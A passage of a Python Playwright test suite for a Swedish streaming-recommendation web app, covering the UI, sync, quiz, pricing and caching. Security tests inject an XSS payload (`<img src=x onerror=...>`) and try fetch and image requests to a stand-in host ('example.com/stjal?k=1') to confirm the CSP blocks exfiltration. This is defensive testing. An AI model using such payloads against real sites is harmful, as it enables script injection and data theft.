    check(pg.locator(".sheet.open").count() == 0, "Escape stänger detaljvyn")
    check(pg.evaluate("!document.querySelector('main').inert"), "sidan är inte inert när rutorna är stängda")
    # Toasten ska synas ovanpå rutorna även efter många öppnade rutor.
    pg.evaluate("""async () => { for (let i = 0; i < 40; i++){ $('detail').classList.add('open'); await null; $('detail').classList.remove('open'); await null; } }""")
    pg.evaluate("$('detail').classList.add('open')"); pg.wait_for_timeout(50)
    check(pg.evaluate("+getComputedStyle($('toast')).zIndex > +getComputedStyle($('detail')).zIndex && sheetSeq === 1"),
          "toasten ligger över rutorna efter 40 öppnade rutor")
    pg.evaluate("closeSheets()"); pg.wait_for_timeout(50)

    # Okända betyg från gisten ignoreras.
    gist["content"] = json.dumps({"v":1,"marks":{"movie/708":{"status":"seen","rating":"toString","t":9e12,
        "item":{"show":{"showType":"movie","tmdbId":"movie/708","title":"Konstigt betyg","imageSet":{}},"added":{},"links":{}}}}})
    pg.evaluate("syncNow()"); pg.wait_for_timeout(800)
    check(pg.evaluate("marks['movie/708'] && marks['movie/708'].status === 'seen' && !('rating' in marks['movie/708']) && seenIcon('toString') === '✓'"),
          "okänt betyg från gisten tas bort")
    pg.evaluate("countCall()")
    check(pg.evaluate("JSON.parse(localStorage.usage).day === dayKey()"), "RapidAPI-anrop räknas per svenskt dygn")

    # För dig: nytt betyg räknas om utan nya rekommendationsanrop, och 👍 ger en egen rad.
    pg.evaluate("closeSheets(); showTab('new')")
    pg.evaluate("setMark('x', { show:{ showType:'movie', tmdbId:'movie/703', title:'Gillad film', imageSet:{} }, added:{}, links:{} }, 'seen', 'up')")
    pg.evaluate("renderForYou()"); pg.wait_for_timeout(1500)
    heads = pg.locator("#forYou h3").all_inner_texts()
    check("Eftersom du gillade Gillad film" in heads, f"rad Eftersom du gillade ({heads})")
    rc = sum(1 for c in calls if c.endswith("/recommendations"))
    pg.evaluate("setMark('x', marks['movie/703'].item, 'seen', 'mid')"); pg.evaluate("renderForYou()"); pg.wait_for_timeout(1000)
    rc2 = sum(1 for c in calls if c.endswith("/recommendations"))
    check(rc2 == rc and "Eftersom du gillade Gillad film" not in pg.locator("#forYou h3").all_inner_texts(),
          f"ändrat betyg hämtar inga nya rekommendationer ({rc} → {rc2})")

    # Bara den senaste 👍-titeln får en rad (även om en titel sparats under två nycklar), och ingen titel visas två gånger i För dig.
    pg.evaluate("""() => { setMark('x', marks['movie/703'].item, 'seen', 'up');
        marks['sa703'] = { ...marks['movie/703'] };
        setMark('x', { show:{ showType:'movie', tmdbId:'movie/712', title:'Annan gillad', imageSet:{} }, added:{}, links:{} }, 'seen', 'up'); marks['movie/712'].t += 1000; }""")
    pg.evaluate("renderForYou()"); pg.wait_for_timeout(1500)
    heads = pg.locator("#forYou h3").all_inner_texts()
    ids = pg.evaluate("[...document.querySelectorAll('#forYou .item')].map(c => c.dataset.tid)")
    check(sum(h.startswith("Eftersom du gillade") for h in heads) == 1 and "Eftersom du gillade Annan gillad" in heads, f"bara en rad Eftersom du gillade, för den senaste 👍 ({heads})")
    check(len(ids) > 0 and len(ids) == len(set(ids)), f"ingen titel visas två gånger i För dig ({len(ids)} kort, {len(set(ids))} olika)")
    # Ger den senaste 👍-titeln för få förslag på dina tjänster provas nästa, så att raden inte försvinner.
    pg.evaluate("""() => { setMark('x', { show:{ showType:'movie', tmdbId:'movie/713', title:'Smal gillad', imageSet:{} }, added:{}, links:{} }, 'seen', 'up');
        marks['movie/713'].t += 5000; }""")
    pg.evaluate("renderForYou()"); pg.wait_for_timeout(1500)
    heads = pg.locator("#forYou h3").all_inner_texts()
    check([h for h in heads if h.startswith("Eftersom du gillade")] == ["Eftersom du gillade Annan gillad"],
          f"för få förslag från senaste 👍 – nästa 👍-titel får raden ({heads})")
    pg.evaluate("delete marks['movie/713']; delete marks['sa703']; store.set('marks', marks)")

    # Såg du klart? efter TV-start.
    pg.evaluate("""() => localStorage.setItem('lastPlayed', JSON.stringify({ id:'movie/709', t:Date.now() - 2*36e5, n:0,
        item:{ show:{ showType:'movie', tmdbId:'movie/709', title:'Startad film', imageSet:{} }, added:{ netflix:0 }, links:{} } }))""")
    check(pg.evaluate("askWatched()") and "Såg du klart Startad film" in pg.locator("#rateBody h2").inner_text()
          and pg.locator("#rateLater").count() == 1, "frågar Såg du klart? efter TV-start")
    check(pg.evaluate("!askWatched()"), "frågar inte igen direkt")
    pg.click("#rate [data-rate='up']"); pg.wait_for_timeout(100)
    check(pg.evaluate("marks['movie/709'].rating === 'up' && localStorage.lastPlayed === 'null'"), "svaret sparas som betyg och frågan försvinner")

    # Hushållet: det ni båda vill se.
    pg.evaluate(f"""() => {{ setMark('x', {{ show:{{ showType:'movie', tmdbId:'movie/705', title:'Båda vill se', imageSet:{{}} }}, added:{{}}, links:{{}} }}, 'want');
        household = [{{ name:'Anna', code:'{HH_CODE}' }}]; saveHousehold(); }}""")
    pg.click("[data-tab='lists']"); pg.click("#listTabs [data-list='together']"); pg.wait_for_timeout(800)
    txt = pg.locator("#listGrid").inner_text()
    check("Vill ni båda se" in txt and "Båda vill se" in txt and "Du + Anna" in txt and "Anna vill se" in txt and "Anna har sett" not in txt,
          "Tillsammans visar det ni båda vill se")
    anna = pg.locator("#listGrid .item", has_text="Anna vill se").inner_text()
    both = pg.locator("#listGrid .item", has_text="Båda vill se").inner_text()
    check("HBO Max" not in anna and "Netflix" in anna and "Inte på dina tjänster" in both,
          f"Tillsammans visar dina tjänster, inte den andras ({anna!r} / {both!r})")
    # Någon i hushållet som heter "Du" blandas inte ihop med dig.
    pg.evaluate(f"household = [{{ name:'Du', code:'{HH_CODE}' }}]; saveHousehold()"); pg.wait_for_timeout(600)
    txt = pg.locator("#listGrid").inner_text()
    check("Du + Du" in txt and "Andra i hushållet vill se" in txt, "en person som heter Du blandas inte ihop med dig")
    pg.evaluate(f"household = [{{ name:'Anna', code:'{HH_CODE}' }}]; saveHousehold()")
    pg.evaluate("closeSheets()"); pg.click("#btnSettings"); pg.wait_for_timeout(100)
    pg.fill("#hhName", "Bo"); pg.fill("#hhCodeIn", "https://gist.github.com/bo/0123456789abcdef0123456789abcdef"); pg.click("#hhAdd")
    check(pg.evaluate("household.length === 2 && household[1].code === '0123456789abcdef0123456789abcdef'") and "Bo" in pg.locator("#hhList").inner_text(),
          "lägga till i hushållet med gist-länk")
    pg.fill("#hhName", "anna"); pg.fill("#hhCodeIn", "1123456789abcdef0123456789abcdef"); pg.click("#hhAdd")
    pg.fill("#hhName", "Du"); pg.fill("#hhCodeIn", "2123456789abcdef0123456789abcdef"); pg.click("#hhAdd")
    check(pg.evaluate("household.map(h => h.name).join(',')") == "Anna,Bo,anna 2,Du 2", "namnen i hushållet blir unika")
    pg.evaluate("closeSheets()")

    # Data från någon annans gist kan inte köra skript, och en trasig cast stoppar inte detaljvyn.
    pg.evaluate("closeSheets(); showTab('lists'); lists.tab = 'together'; renderTogether(true)"); pg.wait_for_timeout(800)
    elak = pg.evaluate("""async () => { const w = await hhWants({ name:'Anna', code:'%s' }); return w['movie/711']?.item; }""" % HH_CODE)
    check(elak and "runtime" not in {k for k, v in elak["show"].items() if v is not None} and elak["show"]["cast"] == []
          and not elak["links"] and elak["added"] == {"netflix": 0} and not (elak["show"]["imageSet"].get("verticalPoster")),
          f"hushållsdata rensas till kända fält och typer ({elak})")
    pg.locator("#listGrid .item", has_text="Elak gist").click(); pg.wait_for_timeout(300)
    check(pg.evaluate("$('detail').classList.contains('open') && !window.__xss"), "titel från elak gist öppnas utan att köra skript")
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/713', title:'Rå', runtime:'<img src=x onerror="window.__xss=2">',
        cast:'sträng', imageSet:{} }, added:{}, links:{}, approx:{} })"""); pg.wait_for_timeout(300)
    check(pg.evaluate("!window.__xss && $('detailBody').querySelector('h2').textContent === 'Rå'"), "detaljvyn skriver aldrig ut speltid som HTML")
    pg.evaluate("closeSheets()")

    # ✕ stänger bara den översta rutan.
    pg.click("#btnSettings"); pg.wait_for_timeout(100)
    pg.evaluate("openDetail('x', { show:{ showType:'movie', tmdbId:'movie/714', title:'Ovanpå', imageSet:{} }, added:{}, links:{}, approx:{} })")
    pg.wait_for_timeout(100); pg.click("#closeDetail"); pg.wait_for_timeout(100)
    check(pg.evaluate("!$('detail').classList.contains('open') && !!topSheet()"), "✕ i detaljvyn stänger bara detaljvyn")
    pg.evaluate("closeSheets()")

    # Längdfilter: döljer kort med fel längd, slår upp längd som saknas och sparar den.
    pg.evaluate("showTab('new')"); pg.wait_for_timeout(300)
    total = pg.locator("#list .item").count()
    pg.click("#btnLen"); pg.wait_for_timeout(100)
    check(pg.locator("#lenChips [data-len]").count() == 5 and pg.locator("#lenChips").is_visible(), "Längd visar fem val (med Hinns före)")
    pg.click("#lenChips [data-len='short']"); pg.wait_for_timeout(1500)
    vis = pg.evaluate("[...document.querySelectorAll('#list .item:not(.lenhide)')].map(c => +c.dataset.len)")
    hid = pg.locator("#list .item.lenhide").count()
    check(total > 0 and vis and all(0 < n <= 90 for n in vis) and hid > 0 and len(vis) + hid == total,
          f"Kort visar bara filmer under 1,5 h ({vis}, {hid} dolda av {total})")
    check("dolda av längdfiltret" in pg.locator("#list + .lenNote").inner_text(), "notis om dolda titlar")
    check(" · 80 min" in pg.locator("#list .item:not(.lenhide) .m").first.inner_text(), "korten visar speltiden")
    check(pg.locator("#btnLen").get_attribute("aria-label") == "Längd: Kort" and "on" in pg.locator("#btnLen").get_attribute("class") and pg.evaluate("localStorage.len") == '"short"', "valet syns på knappen och sparas")
    lc = sum(1 for c in calls if re.match(r"^/movie/\d+$", c))
    pg.click("#lenChips [data-len='long']"); pg.wait_for_timeout(500)
    vis = pg.evaluate("[...document.querySelectorAll('#list .item:not(.lenhide)')].map(c => +c.dataset.len)")
    lc2 = sum(1 for c in calls if re.match(r"^/movie/\d+$", c))
    check(vis and all(n > 120 for n in vis if n > 5) and lc2 == lc,
          f"byte av längd slår inte upp längderna igen ({vis}, anrop {lc} → {lc2})")
    pg.click("#typeChips [data-type='series']"); pg.wait_for_timeout(100)
    check(pg.locator("#lenChips [data-len='long']").inner_text() == "4+ säsonger", "valen visar säsonger för serier")
    pg.click("#typeChips [data-type='all']")
    pg.locator("#list + .lenNote button").click(); pg.wait_for_timeout(200)
    check(pg.locator("#list .item.lenhide").count() == 0 and not pg.locator("#lenChips").is_visible() and pg.evaluate("state.len") == "all",
          "Visa alla längder slår av filtret")
    pg.evaluate("showTab('search')")
    check(not pg.locator("#btnLen").is_visible(), "längdfiltret gäller inte i Sök")
    pg.evaluate("showTab('new')")
    # Okänd längd frågas om efter 2 dygn, känd längd sparas 30 dagar.
    before = len(calls)
    pg.evaluate("""async () => { await bigCache.set('len|movie/990', { t:Date.now() - 3*864e5, n:0 });
        await bigCache.set('len|movie/991', { t:Date.now() - 3*864e5, n:95 }); await lookupLen('movie/990'); await lookupLen('movie/991'); }""")
    got = [c for c in calls[before:] if "/movie/99" in c]
    check(len(got) == 1 and "/movie/990" in got[0] and pg.evaluate("lenCache.get('movie/990') === 80 && lenCache.get('movie/991') === 95"),
          f"okänd längd slås upp igen efter 2 dygn, känd längd sparas ({got})")

    # Rensningen tar bara gamla poster med rätt prefix.
    pg.evaluate("""async () => { await bigCache.set('recs|movie/1', { t:0, results:[] }); await bigCache.set('recs|movie/2', { t:Date.now(), results:[] });
        await bigCache.set('top|gammal', { t:0 }); await bigCache.prune(['prov|', 'recs|', 'hh|'], (k, v) => !(v && Date.now() - v.t < 2*864e5)); }""")
    pg.wait_for_timeout(200)
    check(pg.evaluate("""async () => { const r = await new Promise(ok => { const q = indexedDB.open('nytt-att-se'); q.onsuccess = () => {
        const st = q.result.transaction('cache').objectStore('cache'), a = st.getAllKeys(); a.onsuccess = () => ok(a.result); }; });
        return !r.includes('recs|movie/1') && r.includes('recs|movie/2') && r.includes('top|gammal'); }"""),
          "rensningen tar bara gamla rekommendationer, inte dagslistor")

    # 🎬 Filmquiz: suddig affisch, ledtrådar kostar poäng, statistik och extrarunda.
    pg.evaluate("closeSheets(); localStorage.removeItem('quiz'); localStorage.removeItem('quizStats'); quiz = null; quizStats = { last:'', streak:0, best:0, days:0, total:0 }; updateQuizDot()")
    check(pg.evaluate("$('btnQuiz').classList.contains('dot')"), "quizknappen har en prick när dagens runda inte är spelad")
    pg.click("#btnQuiz"); pg.wait_for_timeout(800)
    n = pg.evaluate("quiz.items.length")
    check(n == 5 and pg.locator("#quizBody .qopts button").count() == 4, f"quizet har {n} frågor med 4 svar")
    # Nästa runda förbereds i bakgrunden, utan titlarna i rundan som spelas nu.
    pg.wait_for_timeout(2000)
    pg.wait_for_function("(JSON.parse(localStorage.quizNext || 'null')?.items || []).length >= 3", timeout=8000)
    check(pg.evaluate("(() => { const nx = JSON.parse(localStorage.quizNext); const cur = new Set(quiz.items.map(i => i.id)); return nx.items.every(i => !cur.has(i.id)); })()"),
          "nästa quizrunda förbereds i bakgrunden, med andra titlar")
    st = pg.locator("#quizBody .qposter img").get_attribute("style")
    check("scale(2.4)" in st and "blur(4.5px)" in st, f"affischen börjar inzoomad och lite suddig ({st})")
    check(pg.evaluate("quiz.items.every(i => i.focus[1] >= 30 && i.focus[1] <= 50 && i.focus[0] >= 35 && i.focus[0] <= 65)"),
          "inzoomningen siktar på övre mitten, så att titeltexten längst ner inte syns i första bilden")
    check(pg.evaluate("quiz.items.every(i => new Set(i.opts).size === 4 && i.opts.includes(i.title))"), "svaren är olika och ett är rätt")
    pg.click("#quizBody [data-q='clue']")
    st = pg.locator("#quizBody .qposter img").get_attribute("style")
    check("scale(1.8)" in st and "blur(3px)" in st and pg.locator("#quizBody .qclue").count() == 1
          and "Värd 3 poäng" in pg.locator("#quizBody").inner_text(), f"ledtråd zoomar ut affischen och kostar en poäng ({st})")
    pg.click(f"#quizBody [data-opt='{pg.evaluate('quiz.items[0].opts.indexOf(quiz.items[0].title)')}']")
    check("Rätt! +3" in pg.locator("#quizBody .qres").inner_text() and pg.locator("#quizBody .qopts button.ok").count() == 1, "rätt svar ger 3 poäng efter en ledtråd")
    check(pg.evaluate("document.activeElement?.dataset.q === 'next' && $('quizBody').querySelector('.qres').getAttribute('role') === 'status'"),
          "efter svaret får Nästa fokus och resultatet läses upp")
    check("filter:none" in pg.locator("#quizBody .qposter img").get_attribute("style").replace(" ", ""), "hela affischen visas efter svaret")
    for i in range(1, n + 1):
        pg.click("#quizBody [data-q='next']")
        if i < n: pg.click(f"#quizBody [data-opt='{pg.evaluate(f'(quiz.items[{i}].opts.indexOf(quiz.items[{i}].title) + 1) % 4')}']")
    txt = pg.locator("#quizBody").inner_text()
    check("3 / 20" in txt and pg.evaluate("quizStats.streak === 1 && quizStats.days === 1 && quizStats.best === 3"), f"resultat och statistik efter rundan ({pg.evaluate('quizStats')})")
    pg.wait_for_timeout(300)
    check(pg.locator("#qTitles .item").count() == n and not pg.evaluate("$('btnQuiz').classList.contains('dot')"), "rundans titlar visas och pricken försvinner")
    before = len(calls); pg.evaluate("closeTop(); openQuiz()"); pg.wait_for_timeout(200)
    check(len(calls) == before and "3 / 20" in pg.locator("#quizBody").inner_text(), "dagens runda byggs inte om när quizet öppnas igen")
    check("Harry" not in pg.evaluate("maskTitle('Harry Potter möter Voldemort', 'Harry Potter och de vises sten')"), "titeln döljs i handlingen")
    m = pg.evaluate("maskTitle('Familjen flyttar till ett hus, men ljuset i huset lockar fram Us.', 'Us')")
    check("hus," in m and "ljuset" in m and "huset" in m and "Us." not in m, f"bara hela ord döljs ({m})")
    d0 = sum(1 for c in calls if c.startswith("/discover/"))
    pg.click("#quizBody [data-q='extra']"); pg.wait_for_timeout(100)
    check(pg.evaluate("quiz.extra && quiz.items.length >= 3") and pg.locator("#quizBody .qopts button").count() == 4
          and sum(1 for c in calls if c.startswith("/discover/")) == d0, "extrarundan öppnas direkt med den förberedda rundan")
    pg.wait_for_timeout(700)
    pg.evaluate("() => { while (!quizDone(quiz)){ document.querySelector('#quizBody [data-opt]').click(); document.querySelector('#quizBody [data-q=next]').click(); } }")
    check(pg.evaluate("quiz.extra && quizStats.days === 1") and "räknas inte" in pg.locator("#quizBody").inner_text(), "extrarundan räknas inte i statistiken")
    pg.evaluate("quizStats.last = prevDay(dayKey()); quizStats.streak = 4; quiz.day = prevDay(dayKey()); closeTop(); openQuiz()"); pg.wait_for_timeout(800)
    pg.evaluate("() => { while (!quizDone(quiz)){ document.querySelector('#quizBody [data-opt]').click(); document.querySelector('#quizBody [data-q=next]').click(); } }")
    check(pg.evaluate("!quiz.extra && quizStats.streak === 5 && quizStats.days === 2"), "en ny dag ger en ny runda och förlänger sviten")
    pg.emulate_media(reduced_motion="reduce")
    check(pg.evaluate("parseFloat(getComputedStyle(document.querySelector('#quizBody .qposter img') || document.body).transitionDuration) < 0.01"),
          "minska rörelse stänger av animationerna")
    pg.emulate_media(reduced_motion="no-preference")
    pg.evaluate("closeSheets()")

    # Nyhetsflödet sparas i IndexedDB, inte i localStorage.
    check(pg.evaluate("""async () => !Object.keys(localStorage).some(k => /^feed\\d*\\|/.test(k))
        && ((await bigCache.get(feedKey()))?.items?.length || 0) > 0"""), "nyhetsflödet sparas i IndexedDB och inte i localStorage")
    pg.evaluate("localStorage.setItem('feed3|gammal', '{}')"); pg.reload(); pg.wait_for_timeout(2500)
    check(pg.evaluate("localStorage.getItem('feed3|gammal') === null"), "gamla flöden i localStorage tas bort")

    # Okänd längd: kort livstid bara för nya titlar.
    check(pg.evaluate("""lenTtl({ n:0, d:'2001-01-01' }) === 30*864e5 && lenTtl({ n:0, d:new Date().toISOString().slice(0,10) }) === 2*864e5
        && lenTtl({ n:0 }) === 2*864e5 && lenTtl({ n:95, d:new Date().toISOString().slice(0,10) }) === 30*864e5"""),
          "okänd längd frågas om efter 2 dygn bara för nya titlar")

    # Sluttid och svensk text/tal i detaljvyn.
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/716', title:'Sluttid', runtime:95, imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{}, svLang:{ netflix:{ t:true, a:false }, hbo:{ t:false, a:true } } })""")
    pg.wait_for_timeout(300)
    et = pg.locator("#endTime").inner_text()
    check(re.search(r"Slutar ca \d\d:\d\d", et) is not None, f"detaljvyn visar när filmen slutar ({et})")
    sv = pg.locator("#svLang").inner_text()
    check(sv == "🇸🇪 Svensk text · Inget svenskt tal", f"detaljvyn visar svensk text/tal för dina tjänster ({sv})")
    check(pg.evaluate("""() => { const l = svLangFromShow({ streamingOptions:{ se:[
          { service:{ id:'netflix' }, type:'subscription', subtitles:[{ locale:{ language:'swe' } }], audios:[{ language:'eng' }] },
          { service:{ id:'netflix' }, type:'rent', audios:[{ language:'swe' }] },
          { service:{ id:'prime' }, type:'subscription' } ] } });
        return l.netflix.t === true && l.netflix.a === false && l.prime.t === null && svLangText({ prime:l.prime }) === ''; }"""),
          "språk läses från Streaming Availability, och okänt visas inte som saknas")
    pg.evaluate("closeSheets()")

    # Tryck på en skådespelare: allt hen medverkat i, nyast först.
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/717', title:'Med skådis', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{} })""")
    pg.wait_for_selector("#people a.person", timeout=3000)
    pg.click("#people a.person"); pg.wait_for_timeout(1200)
    titles = pg.locator("#personResults .item .t").all_inner_texts()
    check(pg.locator("#personView").evaluate("e => e.classList.contains('open')") and "Anna Skådis" in pg.locator("#personBody h2").inner_text(),
          "tryck på skådespelare öppnar hens lista")
    check(titles == ["Serie 731", "Film 732", "Film 730"], f"skådespelarens titlar nyast först, utan pratshower och dubbletter ({titles})")
    up = pg.evaluate("[...document.querySelectorAll('#personUpcoming .item .t')].map(e => e.textContent)")
    upTxt = pg.locator("#personUp").text_content()
    check(up == ["Film 736", "Film 734"] and "Kommande (2)" in upTxt and "Premiär" in upTxt and "Inget datum än" in upTxt
          and not pg.evaluate("document.querySelector('#personUp').open"),
          f"kommande titlar och de utan datum ligger hopfällda i Kommande ({up})")
    check(not any("/movie/736/" in c or "/movie/734/" in c for c in calls), "tjänster slås inte upp för kommande titlar")
    check(pg.evaluate("document.querySelector('[data-pmine=\"0\"]').getAttribute('aria-pressed')") == "true", "filterknapparna har aria-pressed")
    pg.click("[data-pmine='1']"); pg.wait_for_timeout(200)
    mine = pg.locator("#personResults .item .t").all_inner_texts()
    check(mine == ["Film 732", "Film 730"], f"filtret På mina tjänster ({mine})")
    pg.click("[data-pmine='0']"); pg.wait_for_timeout(200)
    pg.locator("#personResults .item").first.click(); pg.wait_for_timeout(500)
    check(pg.evaluate("topSheet().id") == "detail" and pg.locator("#detailBody h2").inner_text() == "Serie 731",
          "titel i skådespelarens lista öppnar detaljvyn överst")
    pg.evaluate("closeTop()")
    check(pg.evaluate("topSheet().id") == "personView", "bakåt från detaljvyn går tillbaka till skådespelarens lista")
    pg.evaluate("closeSheets()")

    # Regissör: samma personvy med regi och manus.
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/717', title:'Med skådis', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{} })""")
    pg.wait_for_selector("#people a.maker", timeout=3000)
    pg.click("#people a.maker"); pg.wait_for_timeout(800)
    crew = pg.locator("#personResults .item .t").all_inner_texts()
    check(crew == ["Film 737"] and pg.locator("#personRole [data-pas='crew']").get_attribute("aria-pressed") == "true",
          f"regissören öppnar personvyn med regi och manus, utan andra jobb ({crew})")
    pg.click("#personRole [data-pas='cast']"); pg.wait_for_timeout(200)
    check(pg.locator("#personResults .item").count() >= 2, "man kan byta till rollerna som skådespelare")

    # Följ en person: det som redan finns räknas som känt, nytt ger en notis i bevakningen.
    check(pg.evaluate("$('followBtn').tagName") == "BUTTON", "Följ är en riktig knapp")
    pg.click("#followBtn"); pg.wait_for_timeout(1200)
    f = pg.evaluate("follows[55]")
    check(f and f["init"] and not f["off"] and "movie/732" in f["known"] and "movie/730" in f["known"] and "tv/731" not in f["known"]
          and "Följer" in pg.locator("#followBtn").inner_text(), f"Följ sparar personen och det som redan finns ({f and f['known']})")
    n0 = pg.evaluate("alerts.length")
    pg.evaluate("follows[55].known = follows[55].known.filter(k => k !== 'movie/732')")
    fresh = pg.evaluate("checkFollow(55, follows[55], false)")
    check(fresh == 1 and pg.evaluate("alerts[0].text") == "Nu på Netflix: Film 732 (2019), med Anna Skådis" and pg.evaluate("alerts.length") == n0 + 1,
          "ny titel med en följd person ger en notis")
    check(pg.evaluate("checkFollow(55, follows[55], false)") == 0, "samma titel ger ingen ny notis")
    pg.evaluate("closeSheets(); $('btnBell').click()"); pg.wait_for_timeout(200)
    check("Anna Skådis" in pg.locator("#follows").inner_text(), "bevakningen visar vem du följer")
    pg.evaluate("syncNow()"); pg.wait_for_timeout(1000)
    check('"follows"' in (gist["content"] or "") and '"55"' in gist["content"], "följda personer synkas i gisten")
    remote = json.loads(gist["content"]); remote["follows"]["55"] = {"name":"Anna Skådis","off":True,"t":9e12}; gist["content"] = json.dumps(remote)
    pg.evaluate("syncNow()"); pg.wait_for_timeout(1000)
    check(pg.evaluate("!isFollowing(55)") and "Anna Skådis" not in pg.locator("#follows").inner_text(), "slutat följa på en annan enhet slår igenom")
    pg.evaluate("closeSheets()")

    # Skådespelarvyn slår bara upp tjänster för det som visas, och slutar när rutan stängs.
    pg.evaluate("store.set('personMine', false)")
    before = len(calls)
    pg.evaluate("openPerson(56, 'Många Roller')"); pg.wait_for_timeout(1500)
    looked = [c for c in calls[before:] if re.match(r"^/movie/30\d\d/watch/providers$", c)]
    check(len(looked) == 36 and pg.locator("#personResults .item").count() == 36, f"bara de 36 första titlarna slås upp ({len(looked)})")
    pg.click("#personMore button"); pg.wait_for_timeout(1200)
    looked = [c for c in calls[before:] if re.match(r"^/movie/30\d\d/watch/providers$", c)]
    check(len(looked) == 72 and pg.locator("#personResults .item").count() == 72, f"Visa fler slår upp nästa omgång ({len(looked)})")
    pg.click("[data-pmine='1']"); pg.wait_for_timeout(1500)
    shown = pg.locator("#personResults .item").count()
    check(shown == 40 and pg.locator("#personMore").inner_text() == "", f"På mina tjänster visar bara färdiga titlar på dina tjänster ({shown})")
    pg.evaluate("closeSheets()")
    before = len(calls)
    pg.evaluate("openPerson(57, 'Många Roller'); setTimeout(closeTop, 0)"); pg.wait_for_timeout(1500)
    looked = [c for c in calls[before:] if c.endswith("/watch/providers")]
    check(len(looked) <= 24, f"uppslagen slutar när rutan stängs ({len(looked)})")
    pg.evaluate("store.set('personMine', false)")

    # Svensk text/tal per tjänst när dina tjänster skiljer sig åt.
    sv2 = pg.evaluate("svLangText({ netflix:{ t:true, a:false }, viaplay:{ t:false, a:false } })")
    check(sv2 == "🇸🇪 Text: Netflix ✓, Viaplay ✗ · Inget svenskt tal", f"svensk text visas per tjänst när de skiljer sig ({sv2})")

    # Sluttiden räknas om medan detaljvyn är öppen.
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/716', title:'Sluttid', runtime:95, imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{} })""")
    pg.evaluate("$('endTime').textContent = 'gammal'; refreshEndTime()")
    check(re.search(r"Slutar ca \d\d:\d\d", pg.locator("#endTime").inner_text()) is not None, "sluttiden räknas om")

    # 💳 Gratis eller betala
    pg.evaluate("closeSheets()")
    pg.evaluate("openDetail('x', { show:{ showType:'movie', tmdbId:'movie/742', title:'Ingår', imageSet:{} }, added:{ netflix:0 }, links:{}, approx:{}, search:true })")
    pg.wait_for_timeout(400)
    check("Ingår i ditt abonnemang på Netflix" in pg.locator("#price").inner_text(), "pris: titel på din tjänst ingår – " + pg.locator("#price").inner_text())
    pg.evaluate("closeSheets()")
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/741', title:'Hyrfilm', imageSet:{},
        streamingOptions:{ se:[{ service:{ id:'prime', name:'Prime Video' }, type:'rent', price:{ amount:'49', currency:'SEK', formatted:'49 SEK' } }] } }, added:{}, links:{}, approx:{}, search:true })""")
    pg.wait_for_timeout(400)
    pr = pg.locator("#price").inner_text().replace("\u00a0", " ")
    check("Kostar extra" in pr and "hyr 49 kr" in pr and "SEK" not in pr and "SF Anytime (hyr)" in pr and pr.count("Prime Video") + pr.count("Amazon Video") == 1
          and "abonnemang du inte har: C More" in pr, "pris: hyra/köpa med pris, en rad per butik – " + pr)
    pg.evaluate("closeSheets()")
    pg.evaluate("openDetail('x', { show:{ showType:'movie', tmdbId:'movie/743', title:'Gratisfilm', imageSet:{} }, added:{}, links:{}, approx:{}, search:true })")
    pg.wait_for_timeout(400)
    pr = pg.locator("#price").inner_text()
    check("Gratis på SVT Play" in pr and "Gratis med reklam på Pluto TV" in pr and "Kostar extra" not in pr, "pris: gratis visas – " + pr)
    pg.evaluate("closeSheets()")
    pg.evaluate("openDetail('x', { show:{ showType:'movie', tmdbId:'movie/745', title:'Helt ny', imageSet:{} }, added:{ netflix:0 }, links:{}, approx:{}, search:true })")
    pg.wait_for_timeout(400)
    pr = pg.locator("#price").inner_text()
    check("Ingår i ditt abonnemang på Netflix" in pr and "Ingen tjänst" not in pr, "pris: säger inte emot Finns på när TMDB saknar data – " + pr)
    check(pg.evaluate("fmtPrice({ formatted:'4,99 €' })") == "4,99 €" and pg.evaluate("fmtPrice({ amount:'39.5', currency:'SEK' })").replace("\u00a0", " ") == "39,50 kr",
          "pris: belopp visas i kronor, annars som tjänsten skriver det")

    # OMDb: ett fel (titeln saknas) sparas ett dygn, så att detaljvyn inte frågar igen varje gång.
    n0 = len(omdb_calls)
    om = pg.evaluate("""async () => { const r = []; for (let i = 0; i < 2; i++){ try{ await ratingsFor('ttmissing'); r.push('ok'); }catch(e){ r.push(e.message); } } return r; }""")
    check(om == ["Movie not found!", "Movie not found!"] and len(omdb_calls) - n0 == 1, f"OMDb: fel sparas och frågas inte om ({om}, {len(omdb_calls) - n0} anrop)")

    # Säkerhet: sidan får inte skicka data till andra adresser än appens tjänster (Content-Security-Policy).
    csp = pg.evaluate("""async () => { try{ await fetch('https://example.com/stjal?k=1'); return 'skickades'; }catch(e){ return 'stoppad'; } }""")
    check(csp == "stoppad" and pg.locator("meta[http-equiv='Content-Security-Policy']").count() == 1, f"CSP stoppar anrop till okända adresser ({csp})")
    # CSP: bilder får bara hämtas från affischvärdarna, så att en bildadress inte kan användas för att skicka iväg nycklar.
    img = pg.evaluate("""() => new Promise(ok => {
        const on = e => { if (e.blockedURI.includes('example.com')){ document.removeEventListener('securitypolicyviolation', on); ok(e.violatedDirective); } };
        document.addEventListener('securitypolicyviolation', on);
        new Image().src = 'https://example.com/stjal.gif?k=1'; setTimeout(() => ok('skickades'), 1500); })""")
    check(img.startswith("img-src"), f"CSP stoppar bilder från okända adresser ({img})")

    # Nätanrop: ett anrop som hänger avbryts med ett begripligt fel i stället för "Söker…" för evigt.
    hung = []
    pg.route(re.compile(r".*/3/movie/999001.*"), lambda route: hung.append(route))   # svarar aldrig
    to = pg.evaluate("""async () => { NET_TIMEOUT = 300; try{ await tmdbGet('/movie/999001'); return 'svar'; }catch(e){ return e.message; } finally{ NET_TIMEOUT = 12000; } }""")
    check(to == "Ingen kontakt med TMDB – försök igen.", f"nätanrop: tidsgräns ger begripligt fel ({to})")
    for h in hung:
        try: h.abort()
        except Exception: pass
    pg.unroute(re.compile(r".*/3/movie/999001.*"))
    # 429 från TMDB: vänta Retry-After och försök en gång till.
    n429 = []
    def tmdb429(route):
        n429.append(1)
        if len(n429) == 1: return route.fulfill(status=429, body="{}", headers={"retry-after":"0.1", "access-control-allow-origin":"*"})
